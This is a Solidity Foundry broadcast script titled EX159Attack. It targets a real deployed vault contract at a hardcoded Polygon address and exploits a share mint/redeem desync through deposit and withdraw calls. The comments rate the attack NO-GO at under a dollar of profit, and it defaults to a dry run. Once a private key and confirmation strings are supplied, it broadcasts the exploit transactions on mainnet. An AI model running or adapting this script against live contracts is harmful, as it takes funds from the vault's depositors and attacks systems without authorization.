// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm159 {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envString(string calldata name) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function addr(uint256 privateKey) external returns (address);
}

interface IBhavishVault {
    function deposit(address _user, address _provider) external payable;
    function withdraw(address _user, uint256 _shares) external;
    function getUserShares(address _user) external view returns (uint256);
    function vaultDeposit() external view returns (uint256 totalDeposit, uint256 maxCapacity, uint256 shares);
    function totalAssets() external view returns (uint256);
}

/// @notice EX-159 guarded Foundry broadcast script for BhavishBalancerVault share mint/redeem desync.
/// VERDICT NO-GO (max ~3.2585 POL = ~$0.1826; below $5). Default DRY_RUN=1 returns after logging.
/// Broadcast is gated by run.sh (chain 137, codehash, A>2D, lockPeriod=0, not paused, lossyWrapper=0)
/// plus explicit CONFIRM_BROADCAST and ACKNOWLEDGE_NO_GO env strings. Reads PRIVATE_KEY from env only.
contract EX159Attack {
    Vm159 constant vm = Vm159(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0x8BA54959441124C315843057cA415DA0C815E161;

    event Plan(
        address indexed caller,
        uint256 indexed chainId,
        string operation,
        uint256 depositWei,
        uint256 totalAssets,
        uint256 totalDeposit,
        uint256 sharesSupply,
        uint256 callerShares,
        uint256 blockTimestamp
    );

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory operation = vm.envOr("OPERATION", string("deposit"));
        uint256 depositWei = vm.envOr("DEPOSIT_WEI", uint256(102808966677844410));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address caller = pk != 0 ? vm.addr(pk) : address(0);
        (uint256 d, , uint256 sSupply) = IBhavishVault(VAULT).vaultDeposit();
        emit Plan(
            caller,
            block.chainid,
            operation,
            depositWei,
            IBhavishVault(VAULT).totalAssets(),
            d,
            sSupply,
            caller == address(0) ? 0 : IBhavishVault(VAULT).getUserShares(caller),
            block.timestamp
        );
        if (dryRun) return;
        require(pk != 0, "PRIVATE_KEY required");
        require(block.chainid == 137, "chain id must be 137 (Polygon)");
        require(
            keccak256(bytes(vm.envString("ACKNOWLEDGE_NO_GO"))) ==
                keccak256("YES_I_UNDERSTAND_SUB5_USD_SHARE_DESYNC"),
            "ACKNOWLEDGE_NO_GO missing"
        );
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) ==
                keccak256("YES_I_UNDERSTAND_EX159_NO_GO"),
            "CONFIRM_BROADCAST missing"
        );
        vm.startBroadcast(pk);
        if (keccak256(bytes(operation)) == keccak256(bytes("deposit"))) {
            IBhavishVault(VAULT).deposit{value: depositWei}(caller, address(0));
        } else if (keccak256(bytes(operation)) == keccak256(bytes("withdraw"))) {
            uint256 shares = IBhavishVault(VAULT).getUserShares(caller);
            require(shares > 0, "no caller shares");
            IBhavishVault(VAULT).withdraw(caller, shares);
        } else {
            revert("OPERATION must be deposit or withdraw");
        }
        vm.stopBroadcast();
    }
}
